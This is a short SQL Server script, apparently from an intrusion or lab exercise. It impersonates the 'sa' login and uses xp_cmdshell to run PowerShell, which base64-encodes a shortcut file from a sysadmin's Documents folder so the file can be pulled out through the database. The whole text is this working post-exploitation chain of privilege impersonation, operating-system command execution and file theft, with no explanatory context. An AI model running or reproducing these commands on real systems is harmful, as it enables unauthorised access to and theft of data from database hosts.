SET NOCOUNT ON;
EXECUTE AS LOGIN = 'sa';
EXEC xp_cmdshell 'powershell -c "[Convert]::ToBase64String([IO.File]::ReadAllBytes(''C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk''))"';
REVERT;
